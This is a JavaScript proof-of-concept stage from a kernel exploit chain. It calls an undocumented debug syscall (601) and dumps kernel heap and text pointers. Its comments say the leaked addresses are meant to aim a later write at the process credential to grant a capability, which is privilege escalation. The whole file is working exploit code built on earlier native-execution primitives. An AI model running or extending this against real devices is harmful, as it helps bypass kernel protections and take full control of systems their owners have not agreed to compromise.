// mdbg_service (sc 601) leak-dump — extract kernel pointers from the ungated leak commands.
//
// Confirmed 2026-12-05: sc601 is callable; cmd 0 + cmd 0x21 work. This probe harvests the ungated
// COPYOUT commands to pull kernel pointers out of the proc debug context (useful to aim a later
// write, e.g. F7's gadget, at a KNOWN kernel address — the cred, to set cap-62):
//   cmd 0    : copyout 8B  *(proc+0x560)                       [benign — baseline]
//   cmd 0x1A : copyout     *(proc_dbg+232)                     [low side effect — a dword]
//   cmd 8    : copyout 40B  *(proc_dbg+96..128) (5 qwords, incl a kernel heap ptr at +96)
//             ** SIDE EFFECT: starts a debug handler, mutates proc_dbg state. Run LAST; earlier
//                beacons are flushed first so they survive if cmd 8 destabilizes the chain. **
//
// All outputs are dumped as raw hex so we can eyeball which qwords are kernel pointers
// (0xffffffff8... text / 0xfffff8... or 0xffffd8... heap/DMAP).
//
// Beacons: MLEAK. Swap over payload.js, lint, reopen the User's Guide.

const MLEAK_SYS = 601;

function mleak_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

let mleak = null;

function poc_run() {
  const backing = native_context.stage.backing;

  const out0 = malloc(0x40);
  for (let i = 0; i < 0x40; i += 8) write64(out0 + i, 0);
  const out1a = malloc(0x40);
  for (let i = 0; i < 0x40; i += 8) write64(out1a + i, 0);
  const out8 = malloc(0x40);
  for (let i = 0; i < 0x40; i += 8) write64(out8 + i, 0);

  // cmd 0: mdbg(0, out0, 0)
  const c0 = mleak_syscall(MLEAK_SYS, [0, out0, 0]);
  // cmd 0x1A: mdbg(0x1A, out1a, 0)  (handler takes outbuf from arg1 = *(uap+8))
  const c1a = mleak_syscall(MLEAK_SYS, [0x1a, out1a, 0]);
  // cmd 8: mdbg(8, out8, 40)  (arg1 = outbuf, arg2 = len<=0x28)  -- LAST, risky
  const c8 = mleak_syscall(MLEAK_SYS, [8, out8, 40]);

  mleak = {
    c0_slot: 1, c1a_slot: 2, c8_slot: 3,
    out0_off: out0 - backing, out1a_off: out1a - backing, out8_off: out8 - backing,
  };
  // order: cmd0, cmd0x1A (safe) then cmd8 (risky) last
  return [c0, c1a, c8];
}

function poc_main() {
  if (!mleak) { beacon('MLEAK', 'state missing'); flush_beacons(); return; }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const q = (off) => {
    const lo = stage_view.getUint32(off, true) >>> 0;
    const hi = stage_view.getUint32(off + 4, true) >>> 0;
    return '0x' + hi.toString(16).padStart(8, '0') + lo.toString(16).padStart(8, '0');
  };
  const dumpN = (off, n) => {
    let s = [];
    for (let i = 0; i < n; i += 8) s.push(q(off + i));
    return s.join(' ');
  };
  beacon('MLEAK', `cmd0 ret=0x${(slot(mleak.c0_slot) >>> 0).toString(16)} out=${dumpN(mleak.out0_off, 8)}`);
  beacon('MLEAK', `cmd0x1A ret=0x${(slot(mleak.c1a_slot) >>> 0).toString(16)} out=${dumpN(mleak.out1a_off, 8)}`);
  flush_beacons();
  beacon('MLEAK', `cmd8 ret=0x${(slot(mleak.c8_slot) >>> 0).toString(16)} out=${dumpN(mleak.out8_off, 40)}`);
  beacon('MLEAK', 'VERDICT: any 0xffffffff8.../0xfffff8.../0xffffd8... qword above is a kernel pointer we can aim a write at');
  flush_beacons();
}
